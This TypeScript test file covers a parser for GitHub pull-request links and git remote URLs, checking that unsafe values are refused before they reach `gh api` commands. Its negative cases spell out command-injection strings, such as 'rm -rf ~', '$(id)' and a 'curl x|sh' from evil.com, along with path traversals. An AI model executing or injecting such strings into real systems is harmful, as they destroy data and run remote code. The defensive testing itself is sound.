// Run: npx tsx src/lib/prReviewRef.test.ts
//
// Naming a PR. Everything `parsePrRef` returns is later spliced into a `gh api`
// path, so the load-bearing assertions are the NEGATIVE ones: nothing with a
// shell metacharacter, a path traversal, or a malformed number may come out.

import assert from 'node:assert/strict';
import {
    findPrRefInText,
    isValidHost,
    isValidOwner,
    isValidRepoName,
    mentionsPrLink,
    parsePrRef,
    parseRemoteList,
    parseRemoteUrl,
    prLabel,
    sameRepo,
    samePr,
    type PrRepo,
} from './prReviewRef';

let n = 0;
const eq = <T,>(actual: T, expected: T, msg: string): void => {
    assert.deepEqual(actual, expected, msg);
    n += 1;
};
const ok = (cond: unknown, msg: string): void => {
    assert.ok(cond, msg);
    n += 1;
};

const gh = (owner: string, repo: string): PrRepo => ({ host: 'github.com', owner, repo });
const refOf = (input: string, fallback?: PrRepo | null) => {
    const r = parsePrRef(input, fallback);
    return r.ok ? r.ref : null;
};

// ── URLs, in every shape people paste them ──────────────────────────────────
const URL_CASES: Array<[string, string]> = [
    ['https://github.com/hope-media-group/hmg-users-service/pull/85', 'hope-media-group/hmg-users-service#85'],
    ['https://github.com/o/r/pull/7/files', 'o/r#7'],
    ['https://github.com/o/r/pull/7/commits/abcdef1', 'o/r#7'],
    ['https://github.com/o/r/pull/7#issuecomment-123', 'o/r#7'],
    ['https://github.com/o/r/pull/7?diff=split&w=1', 'o/r#7'],
    ['github.com/o/r/pull/7', 'o/r#7'],
    ['http://github.com/o/r/pull/7/', 'o/r#7'],
    ['<https://github.com/o/r/pull/7>', 'o/r#7'],
    ['`https://github.com/o/r/pull/7`', 'o/r#7'],
    ['[PR 7](https://github.com/o/r/pull/7)', 'o/r#7'],
    ['https://github.com/o/r/pull/7.', 'o/r#7'],
    ['https://github.com/o/r.git/pull/7', 'o/r#7'],
    ['  https://github.com/O/R/pull/007  ', 'O/R#7'],
    ['o/r#7', 'o/r#7'],
    ['o/r/pull/7', 'o/r#7'],
    ['my-org/my.repo_x#1234', 'my-org/my.repo_x#1234'],
];
for (const [input, label] of URL_CASES) {
    const ref = refOf(input);
    ok(ref !== null, `parses ${input}`);
    eq(ref ? prLabel(ref) : null, label, `${input} → ${label}`);
}
eq(refOf('https://github.com/o/r/pull/7')?.host, 'github.com', 'host defaults to github.com');

// GitHub Enterprise keeps its host, and the short form inherits the fallback's host.
{
    const ghe = refOf('https://git.corp.example.com/team/svc/pull/12');
    eq(ghe?.host, 'git.corp.example.com', 'an Enterprise host is kept');
    const short = refOf('team/svc#12', { host: 'git.corp.example.com', owner: 'x', repo: 'y' });
    eq(short?.host, 'git.corp.example.com', 'the short form inherits the open project host');
}

// ── Bare numbers need the open project's repo ───────────────────────────────
{
    const fallback = gh('hope-media-group', 'hmg-users-service');
    eq(refOf('85', fallback) && prLabel(refOf('85', fallback)!), 'hope-media-group/hmg-users-service#85', '85 + fallback');
    eq(refOf('#85', fallback) && prLabel(refOf('#85', fallback)!), 'hope-media-group/hmg-users-service#85', '#85 + fallback');
    const noFallback = parsePrRef('85', null);
    ok(!noFallback.ok && /full PR URL/.test(noFallback.error), 'a bare number without a repo explains what to give instead');
}

// ── Refusals ────────────────────────────────────────────────────────────────
{
    const issue = parsePrRef('https://github.com/o/r/issues/4');
    ok(!issue.ok && /issue/.test(issue.error), 'an issue link is refused with an explanation');
    ok(!parsePrRef('').ok, 'empty input is refused');
    ok(!parsePrRef('hello world').ok, 'prose is refused');
    ok(!parsePrRef('https://github.com/o/r/pull/0').ok, 'PR 0 is refused');
    ok(!parsePrRef('https://github.com/o/r/pull/99999999999999999999').ok, 'an unsafe integer is refused');
    ok(!parsePrRef('https://github.com/o/r').ok, 'a bare repo link is refused');
}

// 🔴 Nothing shell-shaped survives: owner/repo/host go straight into commands.
for (const hostile of [
    'https://github.com/o;rm -rf ~/r/pull/1',
    'https://github.com/o/r$(id)/pull/1',
    'https://github.com/o/r`id`/pull/1',
    'https://github.com/o/r&calc/pull/1',
    'https://github.com/o/r|x/pull/1',
    'https://github.com/o/../pull/1',
    'https://github.com/../r/pull/1',
    'o;id/r#1',
    'o/r"x#1',
    "o/r'x#1",
    'https://evil.com;curl x|sh/o/r/pull/1',
    'https://github.com/o/r%0a/pull/1',
]) {
    const r = parsePrRef(hostile);
    ok(!r.ok, `refuses ${JSON.stringify(hostile)}`);
}
ok(isValidOwner('hope-media-group') && !isValidOwner('-x') && !isValidOwner('a b') && !isValidOwner('a;b'), 'owner charset');
ok(isValidRepoName('my.repo-x_y') && !isValidRepoName('..') && !isValidRepoName('.') && !isValidRepoName('a/b'), 'repo charset');
ok(isValidHost('github.com') && isValidHost('git.corp.example.com') && !isValidHost('localhost') && !isValidHost('a b.com'), 'host charset');

// ── Finding a link in prose ─────────────────────────────────────────────────
{
    const found = findPrRefInText('can you review https://github.com/o/r/pull/9 when you get a sec?');
    eq(found && prLabel(found), 'o/r#9', 'finds a PR link inside a sentence');
    ok(mentionsPrLink('do a pr of this: https://github.com/hope-media-group/hmg-users-service/pull/85'), 'the incident message carries a PR link');
    ok(!mentionsPrLink('switch to main and git pull'), 'an ordinary git request carries none');
    ok(!mentionsPrLink('see https://github.com/o/r/issues/3'), 'an issue link is not a PR link');
    eq(findPrRefInText('look at https://github.com/o/r/pull/9/files, then reply')?.number, 9, 'trailing punctuation after a /files link');
}

// ── Remotes ─────────────────────────────────────────────────────────────────
{
    const REMOTES: Array<[string, PrRepo | null]> = [
        ['https://github.com/o/r.git', gh('o', 'r')],
        ['https://github.com/o/r', gh('o', 'r')],
        ['https://user:tok@github.com/o/r.git', gh('o', 'r')],
        ['git@github.com:o/r.git', gh('o', 'r')],
        ['git@github.com:o/r', gh('o', 'r')],
        ['ssh://git@github.com/o/r.git', gh('o', 'r')],
        ['git://github.com/o/r.git', gh('o', 'r')],
        ['git@git.corp.example.com:team/svc.git', { host: 'git.corp.example.com', owner: 'team', repo: 'svc' }],
        ['/Users/me/code/r', null],
        ['C:\\code\\r', null],
        ['', null],
    ];
    for (const [url, expected] of REMOTES) eq(parseRemoteUrl(url), expected, `remote ${JSON.stringify(url)}`);

    const list = parseRemoteList(
        [
            'origin\thttps://github.com/me/r.git (fetch)',
            'origin\thttps://github.com/me/r.git (push)',
            'upstream\tgit@github.com:o/r.git (fetch)',
            'upstream\tgit@github.com:o/r.git (push)',
        ].join('\n'),
    );
    eq(list.map((r) => r.name), ['origin', 'upstream'], 'one entry per remote name');
    eq(list[1].repo, gh('o', 'r'), 'the upstream remote resolves to the base repo');
    ok(sameRepo(list[1].repo!, gh('O', 'R')), 'repo comparison is case-insensitive');
    ok(!sameRepo(list[0].repo!, gh('o', 'r')), 'a fork is not the base repo');
    ok(samePr({ ...gh('o', 'r'), number: 1 }, { ...gh('O', 'R'), number: 1 }) && !samePr({ ...gh('o', 'r'), number: 1 }, { ...gh('o', 'r'), number: 2 }), 'samePr');
}

console.log(`prReviewRef: ${n} assertions passed.`);
